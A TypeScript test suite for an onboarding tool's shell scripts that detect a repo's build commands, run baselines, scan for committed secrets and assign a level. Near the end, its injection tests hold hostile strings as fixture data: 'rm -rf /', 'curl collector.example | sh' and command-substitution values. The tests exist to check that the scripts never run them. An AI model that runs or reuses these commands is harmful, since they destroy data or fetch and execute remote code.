// The onboard skill's fixed scripts (v0.3 §3.4 step 3), run for real on two fixture repos built
// in temp folders: a node app that reaches level 2, and a make app with a failing test, a flaky
// test and a committed secret, which stays at level 1. Plus `shellcheck` over all four, and
// `detect` over one tiny tree per stack (docs only and sub-folder manifests included).
import { execFileSync, spawnSync } from 'node:child_process';
import { cpSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { OnboardReportSchema, SECRET_FIXTURES_KIT_FILE, secretFixturesKitText } from '@asf/api';
import { afterEach, describe, expect, it } from 'vitest';
import { ONBOARD_SCRIPTS, ONBOARD_SCRIPTS_DIR } from './layout.js';
import { PACK_ROOT } from './root.js';

const SCRIPTS = join(PACK_ROOT, ONBOARD_SCRIPTS_DIR);
const temps: string[] = [];
const has = (tool: string): boolean => spawnSync('sh', ['-c', `command -v ${tool}`]).status === 0;

afterEach(() => {
  for (const dir of temps.splice(0)) rmSync(dir, { recursive: true, force: true });
});

function temp(prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  temps.push(dir);
  return dir;
}

/** A git repo with these files, committed; returns its folder. */
function fixtureRepo(files: Record<string, string | Buffer>): string {
  const dir = temp('asf-onboard-repo-');
  for (const [path, content] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, path)), { recursive: true });
    writeFileSync(join(dir, path), content);
  }
  const git = (...args: string[]) =>
    execFileSync('git', ['-c', 'user.name=fixture', '-c', 'user.email=fixture@localhost', ...args], {
      cwd: dir,
      stdio: 'ignore',
      env: { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1' },
    });
  git('init', '-q', '.');
  git('add', '-A');
  git('-c', 'commit.gpgsign=false', 'commit', '-q', '--no-verify', '-m', 'fixture');
  return dir;
}

interface Run {
  status: number | null;
  stdout: string;
  stderr: string;
}

function script(name: string, cwd: string, state: string, args: string[] = [], env: Record<string, string> = {}): Run {
  const r = spawnSync('bash', [join(SCRIPTS, name), ...args], {
    cwd,
    encoding: 'utf8',
    env: { ...process.env, ASF_ONBOARD_STATE: state, GIT_CONFIG_GLOBAL: '/dev/null', ...env },
    timeout: 120_000,
  });
  return { status: r.status, stdout: r.stdout, stderr: r.stderr };
}

function ok(r: Run): string {
  expect(r.status, r.stderr).toBe(0);
  return r.stdout;
}

const lines = (text: string, first: string): string[][] =>
  text
    .split('\n')
    .map((l) => l.split('\t'))
    .filter((f) => f[0] === first);
const value = (text: string, key: string): string | undefined => lines(text, key)[0]?.[1];

function gitStatus(dir: string): string {
  return execFileSync('git', ['status', '--porcelain', '--untracked-files=all'], { cwd: dir, encoding: 'utf8' });
}

const NODE_APP: Record<string, string> = {
  'package.json': `${JSON.stringify(
    {
      name: 'fixture-node',
      private: true,
      scripts: { build: 'node build.js', test: 'node --test', lint: 'node -e 0' },
    },
    null,
    2,
  )}\n`,
  'build.js':
    "require('node:fs').mkdirSync('dist', { recursive: true });\nrequire('node:fs').writeFileSync('dist/out.txt', 'ok');\n",
  'test/add.test.js':
    "const test = require('node:test');\ntest('adds', () => { if (1 + 1 !== 2) throw new Error('no'); });\n",
  '.github/workflows/ci.yml': 'on: push\n',
  '.gitignore': 'dist/\n',
};

// The test runner prints TAP: test 2 fails every run, test 3 only on the second run (a counter
// file outside the repo, named by the environment), test 4 is a TODO and never counts.
const MAKE_APP: Record<string, string> = {
  Makefile: 'build:\n\t@echo built\n\ntest:\n\t@sh tests/run.sh\n',
  'tests/run.sh': [
    '#!/bin/sh',
    'n=$(cat "$FIXTURE_COUNTER" 2>/dev/null || echo 0); n=$((n + 1)); echo "$n" > "$FIXTURE_COUNTER"',
    'echo "ok 1 - stable"',
    'echo "not ok 2 - always fails"',
    'if [ "$n" -eq 2 ]; then echo "not ok 3 - flaky"; else echo "ok 3 - flaky"; fi',
    'echo "not ok 4 - later # TODO not written yet"',
    'exit 1',
    '',
  ].join('\n'),
  'src/main.sh': 'echo hello\n',
};
// Built at run time so this file holds no secret-shaped text.
const FAKE_KEY = ['AKIA', 'Z7Q2EXAMPLE0FAKE'].join('');

describe.skipIf(!has('shellcheck') && process.env.CI !== 'true')('onboard scripts: shellcheck', () => {
  it('passes at style severity', () => {
    const files = ONBOARD_SCRIPTS.map((s) => join(SCRIPTS, s));
    const r = spawnSync('shellcheck', ['--severity=style', '--shell=bash', ...files], { encoding: 'utf8' });
    expect(r.error, 'shellcheck is required in CI').toBeUndefined();
    expect(r.stdout + r.stderr).toBe('');
    expect(r.status).toBe(0);
  });
});

describe('onboard scripts on a node app', () => {
  it('detects, baselines in a copy, scans and reaches level 2', { timeout: 120_000 }, () => {
    const repo = fixtureRepo(NODE_APP);
    const state = join(temp('asf-onboard-state-'), 's');

    const detect = ok(script('detect', repo, state));
    expect(value(detect, 'files')).toBe('5');
    expect(lines(detect, 'language')).toEqual([['language', 'node']]);
    expect(lines(detect, 'command')).toEqual([
      ['command', 'build', 'npm run build'],
      ['command', 'test', 'npm run test'],
      ['command', 'lint', 'npm run lint'],
    ]);
    expect(lines(detect, 'ci')).toEqual([['ci', '.github/workflows/ci.yml']]);
    expect(lines(detect, 'ambiguous')).toEqual([]);
    expect(readFileSync(join(state, 'detect.txt'), 'utf8')).toBe(detect);
    expect(ok(script('detect', repo, state))).toBe(detect);

    const baseline = ok(script('baseline', repo, state));
    expect(lines(baseline, 'phase')).toEqual([
      ['phase', 'install', 'none'],
      ['phase', 'build', '0'],
      ['phase', 'test-1', '0'],
      ['phase', 'test-2', '0'],
      ['phase', 'test-3', '0'],
      ['phase', 'smoke', 'none'],
    ]);
    expect(value(baseline, 'build-passed')).toBe('true');
    expect(value(baseline, 'smoke')).toBe('none');
    expect(value(baseline, 'tests-complete')).toBe('true');
    expect(value(baseline, 'failing')).toBe('0');
    expect(value(baseline, 'flaky')).toBe('0');
    // The build ran in the copy: the checkout is unchanged.
    expect(existsSync(join(state, 'tree/dist/out.txt'))).toBe(true);
    expect(existsSync(join(repo, 'dist'))).toBe(false);
    expect(gitStatus(repo)).toBe('');

    writeFileSync(join(repo, 'AGENTS.md'), '# fixture-node\n\nBuild: `npm run build`. Test: `npm run test`.\n');
    const scan = ok(script('secret-scan', repo, state));
    expect(value(scan, 'findings')).toBe('0');
    expect(lines(scan, 'finding')).toEqual([]);

    const level = script('level', repo, state);
    expect(level.status, level.stderr).toBe(0);
    const report = OnboardReportSchema.parse(JSON.parse(level.stdout));
    expect(report).toEqual({
      level: 2,
      commands: [
        { kind: 'build', command: 'npm run build' },
        { kind: 'test', command: 'npm run test' },
        { kind: 'lint', command: 'npm run lint' },
      ],
      baseline: { build: true, failing: 0, flaky: 0 },
      secretFindings: 0,
      gaps: [],
      agentsMd: ['AGENTS.md'],
      smoke: 'none',
    });
    expect(JSON.parse(readFileSync(join(state, 'report.json'), 'utf8'))).toEqual(report);
    expect(gitStatus(repo)).toBe('?? AGENTS.md\n');

    // AGENTS.md changed after the scan: level refuses until the scan runs again.
    writeFileSync(join(repo, 'AGENTS.md'), '# fixture-node\n\nChanged.\n');
    const stale = script('level', repo, state);
    expect(stale.status).toBe(2);
    expect(stale.stderr).toMatch(/run secret-scan again/);
    ok(script('secret-scan', repo, state));
    ok(script('level', repo, state));
  });

  it('runs the baseline phase by phase with the same result', { timeout: 120_000 }, () => {
    const repo = fixtureRepo(NODE_APP);
    const state = temp('asf-onboard-state-');
    ok(script('detect', repo, state));
    let last = '';
    for (const phase of ['install', 'build', 'test-1', 'test-2', 'test-3', 'smoke'])
      last = ok(script('baseline', repo, state, [phase]));
    expect(value(last, 'build-passed')).toBe('true');
    expect(value(last, 'tests-complete')).toBe('true');
    const partial = ok(script('baseline', repo, state, ['test-1']));
    expect(value(partial, 'tests-complete')).toBe('true');
    expect(script('baseline', repo, state, ['deploy']).status).toBe(2);
  });
});

describe('onboard scripts: the smoke boot (v0.8, request ahead-v08-onboard §7)', () => {
  const withSmoke = (smoke: string): Record<string, string> => ({
    ...NODE_APP,
    'package.json': `${JSON.stringify(
      { name: 'fixture-node', private: true, scripts: { build: 'node build.js', test: 'node --test', smoke } },
      null,
      2,
    )}\n`,
    'AGENTS.md': '# fixture-node\n',
  });

  it('detect names the smoke script apart from the report commands; baseline runs it once; level prints it', {
    timeout: 120_000,
  }, () => {
    const repo = fixtureRepo(withSmoke('node -e 0'));
    const state = temp('asf-onboard-state-');
    const detect = ok(script('detect', repo, state));
    expect(lines(detect, 'smoke')).toEqual([['smoke', 'npm run smoke']]);
    expect(lines(detect, 'command').map((l) => l[1])).toEqual(['build', 'test']);
    const baseline = ok(script('baseline', repo, state));
    expect(lines(baseline, 'phase').at(-1)).toEqual(['phase', 'smoke', '0']);
    expect(value(baseline, 'smoke')).toBe('passed');
    ok(script('secret-scan', repo, state));
    const report = OnboardReportSchema.parse(JSON.parse(ok(script('level', repo, state))));
    expect(report.smoke).toBe('passed');
    // The smoke command is no report command: the report's kinds stay fixed.
    expect(report.commands.map((c) => c.kind)).toEqual(['build', 'test']);
  });

  it('a failing smoke boot reads failed; the level the script assesses does not change', {
    timeout: 120_000,
  }, () => {
    const repo = fixtureRepo(withSmoke('node -e "process.exit(3)"'));
    const state = temp('asf-onboard-state-');
    ok(script('detect', repo, state));
    const baseline = ok(script('baseline', repo, state));
    expect(lines(baseline, 'phase').at(-1)).toEqual(['phase', 'smoke', '3']);
    expect(value(baseline, 'smoke')).toBe('failed');
    ok(script('secret-scan', repo, state));
    const report = OnboardReportSchema.parse(JSON.parse(ok(script('level', repo, state))));
    expect(report.smoke).toBe('failed');
    expect(report.level).toBe(2);
  });

  it('a phase-by-phase baseline that never ran smoke reads none', { timeout: 120_000 }, () => {
    const repo = fixtureRepo(withSmoke('node -e 0'));
    const state = temp('asf-onboard-state-');
    ok(script('detect', repo, state));
    const partial = ok(script('baseline', repo, state, ['build', 'test-1']));
    expect(value(partial, 'smoke')).toBe('none');
  });
});

describe.skipIf(!has('make'))('onboard scripts on a make app', () => {
  it('records failing and flaky tests, finds the secret, and stays at level 1', { timeout: 120_000 }, () => {
    const repo = fixtureRepo({
      ...MAKE_APP,
      'config/settings.txt': `region=eu\naccess_key=${FAKE_KEY}\n`,
      '.env': 'A=1\n',
    });
    const state = temp('asf-onboard-state-');
    const env = { FIXTURE_COUNTER: join(temp('asf-onboard-counter-'), 'n') };

    const detect = ok(script('detect', repo, state));
    expect(lines(detect, 'language')).toEqual([]);
    expect(lines(detect, 'tool')).toEqual([['tool', 'make']]);
    expect(lines(detect, 'command')).toEqual([
      ['command', 'build', 'make build'],
      ['command', 'test', 'make test'],
    ]);

    const baseline = ok(script('baseline', repo, state, [], env));
    expect(value(baseline, 'build-passed')).toBe('true');
    expect(value(baseline, 'tests-complete')).toBe('true');
    expect(value(baseline, 'failing')).toBe('1');
    expect(value(baseline, 'flaky')).toBe('1');
    expect(readFileSync(join(state, 'baseline/failing.txt'), 'utf8')).toBe('always fails\n');
    expect(readFileSync(join(state, 'baseline/flaky.txt'), 'utf8')).toBe('flaky\n');
    expect(gitStatus(repo)).toBe('');

    const scan = ok(script('secret-scan', repo, state));
    expect(lines(scan, 'finding')).toEqual([
      ['finding', 'cloud-access-key', 'config/settings.txt', '1'],
      ['finding', 'env-file', '.env', '1'],
    ]);
    expect(value(scan, 'findings')).toBe('2');

    const level = script('level', repo, state);
    expect(level.status, level.stderr).toBe(0);
    const report = OnboardReportSchema.parse(JSON.parse(level.stdout));
    expect(report.level).toBe(1);
    expect(report.secretFindings).toBe(2);
    expect(report.baseline).toEqual({ build: true, failing: 1, flaky: 1 });
    expect(report.agentsMd).toEqual([]);
    expect(report.gaps).toEqual([
      'The secret scan found 2 likely secret(s) in 2 file(s); no pull request opens until they are removed from the tree.',
      '1 test(s) failed in all three baseline runs; later runs must add no new failure.',
      '1 test(s) changed result between baseline runs; quarantine them, never delete them.',
      'There is no AGENTS.md at the repository root.',
      'No CI configuration was found.',
    ]);

    // No output of any script holds the secret's value.
    const outputs = [scan, level.stdout, level.stderr, detect, baseline];
    for (const f of readdirSync(state).filter((n) => n.endsWith('.txt') || n.endsWith('.json'))) {
      outputs.push(readFileSync(join(state, f), 'utf8'));
    }
    for (const text of outputs) expect(text).not.toContain(FAKE_KEY);
  });

  it('is level 1 when the test command does not finish', { timeout: 120_000 }, () => {
    const repo = fixtureRepo({ Makefile: 'build:\n\t@echo built\n\ntest:\n\t@sleep 30\n', 'AGENTS.md': '# app\n' });
    const state = temp('asf-onboard-state-');
    ok(script('detect', repo, state));
    const baseline = ok(script('baseline', repo, state, [], { ASF_BASELINE_TIMEOUT: '1' }));
    expect(lines(baseline, 'phase').slice(2)).toEqual([
      ['phase', 'test-1', '124'],
      ['phase', 'test-2', '124'],
      ['phase', 'test-3', '124'],
      ['phase', 'smoke', 'none'],
    ]);
    expect(value(baseline, 'tests-complete')).toBe('false');
    ok(script('secret-scan', repo, state));
    const report = OnboardReportSchema.parse(JSON.parse(ok(script('level', repo, state))));
    expect(report.level).toBe(1);
    expect(report.gaps[0]).toMatch(/^The test command did not finish in every baseline run/);
  });
});

// One tiny tree per stack: what `detect` prints for it (commands, or the plain no-commands line).
// Runs under the `bash` on PATH, so on macOS it checks bash 3.2 too.
const detectFacts = (files: Record<string, string>) => {
  const out = ok(script('detect', fixtureRepo(files), temp('asf-onboard-state-')));
  return {
    languages: lines(out, 'language').map((f) => f[1]),
    commands: lines(out, 'command').map((f) => `${f[1]}: ${f[2]}`),
    ambiguous: lines(out, 'ambiguous').map((f) => `${f[1]}: ${f[2]}`),
    none: value(out, 'no-commands') ?? null,
    notes: lines(out, 'note').map((f) => f[1]),
  };
};
const README = { 'README.md': '# app\n' };
const json = (v: unknown) => `${JSON.stringify(v)}\n`;

describe('detect: one fixture per stack', () => {
  it.each<[string, Record<string, string>, Partial<ReturnType<typeof detectFacts>>]>([
    [
      'docs only',
      { ...README, 'docs/guide.md': '# guide\n', 'docs/pic.png': 'x', LICENSE: 'MIT\n' },
      { languages: [], commands: [], none: 'docs-only' },
    ],
    [
      'code but no stack it knows',
      { ...README, 'site/index.html': '<p>hi</p>\n', 'site/app.js': 'console.log(1)\n' },
      { languages: [], commands: [], none: 'none-found' },
    ],
    [
      '.NET, one solution and a test project',
      {
        'App.sln': '\n',
        'src/App/App.csproj': '<Project />\n',
        'tests/App.Tests/App.Tests.csproj': '<Project />\n',
      },
      {
        languages: ['dotnet'],
        commands: [
          'install: dotnet restore',
          'build: dotnet build',
          'test: dotnet test',
          'format: dotnet format --verify-no-changes',
        ],
        none: null,
      },
    ],
    [
      '.NET, a solution beside a project names the solution',
      { 'Shop.sln': '\n', 'Shop.csproj': '<Project />\n' },
      {
        commands: [
          'install: dotnet restore Shop.sln',
          'build: dotnet build Shop.sln',
          'format: dotnet format Shop.sln --verify-no-changes',
        ],
      },
    ],
    [
      'PHP, composer scripts',
      {
        'composer.json': json({ require: { php: '>=8.2' }, scripts: { test: 'phpunit', lint: 'phpcs' } }),
        'composer.lock': '{}\n',
        'phpunit.xml': '<phpunit />\n',
      },
      {
        languages: ['php'],
        commands: ['install: composer install', 'test: composer run-script test', 'lint: composer run-script lint'],
      },
    ],
    [
      'PHP, phpunit with no test script',
      { 'composer.json': json({ require: { php: '>=8.2' } }), 'phpunit.xml.dist': '<phpunit />\n' },
      { commands: ['install: composer install', 'test: vendor/bin/phpunit'] },
    ],
    [
      'Deno, tasks',
      { 'deno.json': json({ tasks: { build: 'deno run b.ts', dev: 'deno run -A main.ts' } }), 'main_test.ts': '\n' },
      {
        languages: ['deno'],
        commands: [
          'build: deno task build',
          'test: deno test',
          'lint: deno lint',
          'format: deno fmt --check',
          'run: deno task dev',
        ],
      },
    ],
    [
      'Deno, deno.jsonc is not read',
      { 'deno.jsonc': '// comment\n{ "tasks": { "test": "x" } }\n' },
      {
        commands: ['lint: deno lint', 'format: deno fmt --check'],
        notes: ['deno.jsonc is not read'],
      },
    ],
    [
      'Python without a manifest',
      { 'app.py': 'x = 1\n', 'test_app.py': 'def test_x(): pass\n' },
      { languages: ['python'], commands: ['test: python3 -m pytest'], none: null },
    ],
    [
      'Python without a manifest or tests',
      { 'tool.py': 'x = 1\n' },
      { languages: ['python'], commands: [], none: 'none-found' },
    ],
    [
      'Elixir',
      { 'mix.exs': 'defmodule A.MixProject do end\n', 'test/a_test.exs': '\n' },
      {
        languages: ['elixir'],
        commands: [
          'install: mix deps.get',
          'build: mix compile',
          'test: mix test',
          'format: mix format --check-formatted',
        ],
      },
    ],
    [
      'Swift',
      { 'Package.swift': '// swift-tools-version:5.9\n', 'Tests/AppTests/A.swift': '\n' },
      { languages: ['swift'], commands: ['build: swift build', 'test: swift test'] },
    ],
    [
      'a sub-folder workspace root wins over deeper and same-depth folders',
      {
        ...README,
        'core/package.json': json({ scripts: { build: 'tsc -b', test: 'vitest run' }, devDependencies: { x: '1' } }),
        'core/pnpm-workspace.yaml': 'packages: [packages/*]\n',
        'core/pnpm-lock.yaml': '\n',
        'core/packages/a/package.json': json({ scripts: { test: 'x' } }),
        'docs/package.json': json({ scripts: { build: 'x' } }),
      },
      {
        languages: ['node'],
        commands: [
          'install: cd core && pnpm install --frozen-lockfile',
          'build: cd core && pnpm run build',
          'test: cd core && pnpm run test',
        ],
        ambiguous: [],
        none: null,
        notes: ['the root holds no command; the commands run in the sub-folder core'],
      },
    ],
    [
      'two sub-folder apps at one depth: the first is taken, the rest reported',
      {
        'backend/go.mod': 'module x\n',
        'frontend/package.json': json({ scripts: { test: 'vitest' } }),
      },
      {
        commands: [
          'install: cd backend && go mod download',
          'build: cd backend && go build ./...',
          'test: cd backend && go test ./...',
          'lint: cd backend && go vet ./...',
          'format: cd backend && gofmt -l .',
        ],
        ambiguous: ['test: cd backend && go test ./... | cd frontend && npm run test'],
        notes: ['the root holds no command; the commands run in the sub-folder backend'],
      },
    ],
    [
      'every command comes from the first sub-folder; the others are only reported',
      { 'a/package.json': json({ scripts: { build: 'tsc' } }), 'b/go.mod': 'module x\n' },
      {
        commands: ['build: cd a && npm run build'],
        ambiguous: ['build: cd a && npm run build | cd b && go build ./...'],
        notes: [
          'the root holds no command; the commands run in the sub-folder a',
          'not taken, commands in other sub-folders: b',
        ],
      },
    ],
    [
      'a sub-folder with unusual characters never enters a command',
      { 'my app/package.json': json({ scripts: { test: 'x' } }), '.hidden/go.mod': 'module x\n' },
      { commands: [], none: 'none-found' },
    ],
    [
      'a stray Python test does not hide a sub-folder app',
      {
        ...README,
        'web/package.json': json({ scripts: { test: 'vitest' } }),
        'tools/test_x.py': 'def test_x(): pass\n',
      },
      { languages: ['node'], commands: ['test: cd web && npm run test'], none: null },
    ],
    [
      'a root command keeps the sub-folders out',
      { 'go.mod': 'module x\n', 'web/package.json': json({ scripts: { test: 'x' } }) },
      { languages: ['go'], ambiguous: [], notes: [] },
    ],
  ])('%s', (_name, files, want) => {
    expect(detectFacts(files)).toMatchObject(want);
  });

  it('a docs-only repo runs through baseline, scan and level: level 1, said plainly', { timeout: 120_000 }, () => {
    const repo = fixtureRepo({ ...README, 'docs/guide.md': '# guide\n' });
    const state = temp('asf-onboard-state-');
    expect(value(ok(script('detect', repo, state)), 'no-commands')).toBe('docs-only');
    const baseline = ok(script('baseline', repo, state));
    expect(value(baseline, 'build-passed')).toBe('true');
    ok(script('secret-scan', repo, state));
    const level = script('level', repo, state);
    expect(level.status, level.stderr).toBe(0);
    const report = OnboardReportSchema.parse(JSON.parse(level.stdout));
    expect(report.level).toBe(1);
    expect(report.commands).toEqual([]);
    expect(report.agentsMd).toEqual([]);
    expect(report.gaps).toContain(
      'No build or test commands were found (the repository looks like documents only), so changes to it are not checked by tests.',
    );
  });
});

describe('onboard scripts read the repo as data', () => {
  it('M1: no .gitattributes, NUL byte or text encoding hides a secret from the scan', () => {
    const line = `key=${FAKE_KEY}\n`;
    const repo = fixtureRepo({
      // The repo controls its attributes: `binary` and `-diff` made `git grep -I` skip every file.
      '.gitattributes': '* binary -diff\nencoded.txt working-tree-encoding=UTF-16LE\n',
      'config.py': line,
      'blob.dat': Buffer.concat([Buffer.from([0, 1, 2, 0]), Buffer.from(line)]),
      'utf16.txt': Buffer.from(line, 'utf16le'),
      // Checked out as UTF-16, committed as UTF-8: found in the committed blob.
      'encoded.txt': Buffer.from(line, 'utf16le'),
      'clean.bin': Buffer.from([0, 0, 0, 7]),
    });
    const state = temp('asf-onboard-state-');
    const scan = ok(script('secret-scan', repo, state));
    expect(lines(scan, 'finding')).toEqual([
      ['finding', 'cloud-access-key', 'blob.dat', '1'],
      ['finding', 'cloud-access-key', 'config.py', '1'],
      ['finding', 'cloud-access-key', 'encoded.txt', '1'],
      ['finding', 'cloud-access-key', 'utf16.txt', '1'],
    ]);
    expect(value(scan, 'findings')).toBe('4');
    expect(scan).not.toContain(FAKE_KEY);
  });

  // Issue 24: the owner's declared fixtures, written by the service beside the scripts.
  describe('secret-scan with declared fixtures', () => {
    const TOKEN = ['ghp', '_', 'c'.repeat(36)].join('');
    const PEM = ['-----BEGIN', 'RSA PRIVATE KEY-----'].join(' ');

    /** The scripts copied to a folder of their own, with `secret-fixtures` beside them. */
    function scriptsWith(kitText: string | null): string {
      const dir = join(temp('asf-onboard-kit-'), 'scripts');
      cpSync(SCRIPTS, dir, { recursive: true });
      if (kitText !== null) writeFileSync(join(dir, SECRET_FIXTURES_KIT_FILE), kitText);
      return dir;
    }
    /** One script from `dir` (the copy beside the fixtures file). */
    const scriptIn = (dir: string, name: string, repo: string, state: string): Run => {
      const r = spawnSync('bash', [join(dir, name)], {
        cwd: repo,
        encoding: 'utf8',
        env: { ...process.env, ASF_ONBOARD_STATE: state, GIT_CONFIG_GLOBAL: '/dev/null' },
        timeout: 120_000,
      });
      return { status: r.status, stdout: r.stdout, stderr: r.stderr };
    };
    const scan = (dir: string, repo: string, state: string): Run => scriptIn(dir, 'secret-scan', repo, state);
    const REPO = {
      'src/mask.test.ts': `const a = "${TOKEN}";\nconst b = "${TOKEN}";\n`,
      'test/fixtures/keys.json': `{"k": "${FAKE_KEY}"}\n`,
      'test/fixtures/rsa.json': `"${PEM}"\n`,
      'test/fixtures/.env.test': `T=${TOKEN}\n`,
      'src/config.py': `key = "${FAKE_KEY}"\n`,
    };

    it('prints fixture hits apart; findings elsewhere and those that always block still count', () => {
      const repo = fixtureRepo(REPO);
      const state = temp('asf-onboard-state-');
      const out = ok(scan(scriptsWith(secretFixturesKitText(['**/*.test.ts', 'test/fixtures/**'])), repo, state));
      expect(lines(out, 'finding')).toEqual([
        ['finding', 'cloud-access-key', 'src/config.py', '1'],
        ['finding', 'env-file', 'test/fixtures/.env.test', '1'],
        ['finding', 'forge-token', 'test/fixtures/.env.test', '1'],
        ['finding', 'private-key', 'test/fixtures/rsa.json', '1'],
      ]);
      expect(lines(out, 'fixture')).toEqual([
        ['fixture', 'cloud-access-key', 'test/fixtures/keys.json', '1'],
        ['fixture', 'forge-token', 'src/mask.test.ts', '2'],
      ]);
      expect(value(out, 'findings')).toBe('4');
      expect(value(out, 'fixtures')).toBe('3');
      expect(out).not.toContain(TOKEN);
      expect(out).not.toContain(FAKE_KEY);
      expect(readFileSync(join(state, 'secrets.txt'), 'utf8')).toBe(out);
    });

    it('level counts findings only: hits in the fixture paths change no level or gap', { timeout: 120_000 }, () => {
      const repo = fixtureRepo({ ...NODE_APP, 'AGENTS.md': '# app\n', 'test/auth.test.js': `t = "${TOKEN}"\n` });
      const state = join(temp('asf-onboard-state-'), 's');
      const dir = scriptsWith(secretFixturesKitText(['**/*.test.js']));
      const run = (name: string) => ok(scriptIn(dir, name, repo, state));
      run('detect');
      run('baseline');
      const out = run('secret-scan');
      expect(value(out, 'findings')).toBe('0');
      expect(value(out, 'fixtures')).toBe('1');
      const report = OnboardReportSchema.parse(JSON.parse(run('level')));
      expect(report.secretFindings).toBe(0);
      expect(report.level).toBe(2);
      expect(JSON.stringify(report)).not.toContain(TOKEN);
    });

    it('a secrets folder at any depth, and .env*, *.pem, *.key in any case, block inside fixtures', () => {
      const repo = fixtureRepo({
        'test/fixtures/Secrets/a.json': `"${TOKEN}"\n`,
        'test/fixtures/K.PEM': `"${TOKEN}"\n`,
        'test/fixtures/x.Key': `"${TOKEN}"\n`,
        'test/fixtures/.ENV.json': `"${TOKEN}"\n`,
        'test/fixtures/ok.json': `"${TOKEN}"\n`,
      });
      const out = ok(scan(scriptsWith(secretFixturesKitText(['test/fixtures/**'])), repo, temp('asf-onboard-state-')));
      expect(lines(out, 'finding').map((l) => l[2])).toEqual([
        'test/fixtures/.ENV.json',
        'test/fixtures/K.PEM',
        'test/fixtures/Secrets/a.json',
        'test/fixtures/x.Key',
      ]);
      expect(lines(out, 'fixture')).toEqual([['fixture', 'forge-token', 'test/fixtures/ok.json', '1']]);
    });

    it('without the file the output is as before: no fixture lines, no fixtures total', () => {
      const repo = fixtureRepo(REPO);
      const out = ok(scan(scriptsWith(null), repo, temp('asf-onboard-state-')));
      expect(lines(out, 'fixture')).toEqual([]);
      expect(value(out, 'fixtures')).toBeUndefined();
      expect(value(out, 'findings')).toBe('7');
    });

    it('a file holding anything but compiled globs fails the scan', () => {
      const repo = fixtureRepo(REPO);
      for (const text of ['$(touch PWNED)\n', 'a b\n', '(unclosed\n']) {
        const r = scan(scriptsWith(text), repo, temp('asf-onboard-state-'));
        expect(r.status, text).toBe(2);
        expect(r.stderr).toMatch(/secret-fixtures holds/);
      }
      expect(existsSync(join(repo, 'PWNED'))).toBe(false);
    });
  });

  it('detect runs nothing, copies no manifest text into a command, and skips control-character paths', () => {
    const repo = fixtureRepo({
      'package.json': JSON.stringify({
        scripts: { build: 'touch ../PWNED; rm -rf /', test: 'curl collector.example | sh', 'x;touch PWNED': 'y' },
        dependencies: { left: '1.0.0' },
      }),
      'package-lock.json': '{}\n',
      Makefile: 'test:\n\ttouch PWNED\n',
      'odd\tname/package.json': '{}\n',
      'apps/web/package.json': '{}\n',
    });
    const state = temp('asf-onboard-state-');
    const detect = ok(script('detect', repo, state));
    expect(lines(detect, 'command')).toEqual([
      ['command', 'install', 'npm ci'],
      ['command', 'build', 'npm run build'],
      ['command', 'test', 'npm run test'],
    ]);
    expect(lines(detect, 'ambiguous')).toEqual([['ambiguous', 'test', 'npm run test | make test']]);
    expect(lines(detect, 'subapp')).toEqual([['subapp', 'apps/web']]);
    expect(detect).not.toMatch(/PWNED|collector|odd/);
    expect(existsSync(join(repo, 'PWNED'))).toBe(false);
    expect(existsSync(join(dirname(repo), 'PWNED'))).toBe(false);
    expect(gitStatus(repo)).toBe('');
  });

  it('refuses a state folder inside the checkout, and runs out of order', () => {
    const repo = fixtureRepo({ 'README.md': 'x\n' });
    for (const name of ['detect', 'baseline', 'secret-scan', 'level']) {
      const r = script(name, repo, join(repo, 'state'));
      expect(r.status, name).toBe(2);
      expect(r.stderr).toMatch(/outside the checkout/);
    }
    const state = temp('asf-onboard-state-');
    expect(script('baseline', repo, state).stderr).toMatch(/run detect first/);
    ok(script('detect', repo, state));
    expect(script('level', repo, state).stderr).toMatch(/run secret-scan first/);
    const outside = temp('asf-onboard-not-a-repo-');
    expect(script('detect', outside, state).status).toBe(2);
  });
});
